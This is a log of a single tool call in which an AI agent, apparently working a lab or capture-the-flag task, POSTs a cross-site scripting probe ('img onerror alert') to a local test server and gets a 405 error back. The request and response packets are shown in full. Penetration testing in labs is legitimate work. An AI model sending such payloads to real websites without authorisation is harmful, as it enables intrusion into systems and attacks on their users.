# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: test_post_method_page_alert
- **Call ID**: 3IdU8LzWxgif0vGSUnrtxY20XSg

## Parameters

Parameter generation took **4.79s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "test_post_method_page_alert",
  "params": {
    "url": "http://127.0.0.1:32785/page",
    "method": "POST",
    "post-params": "name=<img src=x onerror=\"alert('XSS')\"",
    "timeout": 10,
    "redirect-times": 3,
    "show-request": "yes",
    "https": "auto"
  }
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name=<img src=x onerror="alert('XSS')"
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32785/page)
[info] request packet (300 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 56
Content-Type: application/x-www-form-urlencoded

name=%3Cimg+src%3Dx+onerror%3D%22alert%28%27XSS%27%29%22
[info] remote 127.0.0.1:32785 is open
[info] dns: 640ns, connect: 498.28µs, server: 4.667372ms, total: 6.36532ms
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] request packet [size:300] saved to /home/djx/yakit-projects/temp/http-request-4006368317.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-2231672695.txt
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 12:43:13 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>

``````````

## STDERR

(empty)
